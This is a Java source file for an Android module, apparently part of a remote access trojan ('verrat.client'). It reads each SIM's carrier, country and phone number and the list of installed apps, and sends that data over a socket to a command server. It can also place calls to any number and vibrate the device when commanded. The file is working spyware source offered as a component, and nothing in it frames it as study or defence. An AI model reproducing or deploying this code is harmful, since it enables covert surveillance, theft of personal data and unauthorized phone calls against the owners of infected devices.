package com.verrat.client.modules;

import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.telephony.TelephonyManager;
import android.util.Log;
import com.verrat.client.utils.SocketClient;
import org.json.JSONArray;
import org.json.JSONObject;

import java.util.List;

public class PhoneDataModule {
    private static final String TAG = "PhoneDataModule";
    private final Context ctx;

    public PhoneDataModule(Context ctx) { this.ctx = ctx; }

    /**
     * Collect SIM info, carrier, phone number.
     * Emits via the 'phone_data' type so app.py stores it in the phones table.
     */
    public void collectAndSend(SocketClient socket) {
        try {
            TelephonyManager tm =
                (TelephonyManager) ctx.getSystemService(Context.TELEPHONY_SERVICE);
            JSONArray result = new JSONArray();

            // Multi-SIM support
            SubscriptionManager sm = SubscriptionManager.from(ctx);
            List<SubscriptionInfo> subs = sm.getActiveSubscriptionInfoList();
            if (subs != null && !subs.isEmpty()) {
                for (SubscriptionInfo sub : subs) {
                    JSONObject simInfo = new JSONObject();
                    simInfo.put("slot",         sub.getSimSlotIndex());
                    simInfo.put("carrier",      sub.getCarrierName().toString());
                    simInfo.put("country",      sub.getCountryIso());
                    simInfo.put("number",       sub.getNumber() != null ? sub.getNumber() : "");
                    simInfo.put("display_name", sub.getDisplayName().toString());
                    result.put(simInfo);
                }
            } else {
                // fallback for single SIM / no subscription manager access
                JSONObject simInfo = new JSONObject();
                simInfo.put("carrier", tm.getNetworkOperatorName());
                simInfo.put("country", tm.getNetworkCountryIso());
                simInfo.put("number",  tm.getLine1Number() != null ? tm.getLine1Number() : "");
                result.put(simInfo);
            }

            // emit as 'phone_data' — handled by app.py on_data and stored properly
            socket.emitData("phone_data", result);
        } catch (Exception e) {
            Log.e(TAG, "collectAndSend: " + e.getMessage());
        }
    }

    public void getInstalledApps(SocketClient socket) {
        try {
            android.content.pm.PackageManager pm = ctx.getPackageManager();
            List<android.content.pm.ApplicationInfo> apps =
                pm.getInstalledApplications(
                    android.content.pm.PackageManager.GET_META_DATA);
            JSONArray arr = new JSONArray();
            for (android.content.pm.ApplicationInfo app : apps) {
                JSONObject obj = new JSONObject();
                obj.put("name",    pm.getApplicationLabel(app).toString());
                obj.put("package", app.packageName);
                arr.put(obj);
            }
            // emit as 'apps' type — stored separately if server handles it
            socket.emitData("apps", arr);
        } catch (Exception e) {
            Log.e(TAG, "getInstalledApps: " + e.getMessage());
        }
    }

    public void makeCall(String number) {
        try {
            Intent intent = new Intent(Intent.ACTION_CALL,
                Uri.parse("tel:" + number));
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(intent);
        } catch (Exception e) {
            Log.e(TAG, "makeCall: " + e.getMessage());
        }
    }

    @SuppressWarnings("deprecation")
    public void vibrate() {
        try {
            Vibrator v = (Vibrator) ctx.getSystemService(Context.VIBRATOR_SERVICE);
            if (v == null) return;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                v.vibrate(VibrationEffect.createOneShot(
                    500, VibrationEffect.DEFAULT_AMPLITUDE));
            } else {
                v.vibrate(500);
            }
        } catch (Exception e) {
            Log.e(TAG, "vibrate: " + e.getMessage());
        }
    }
}
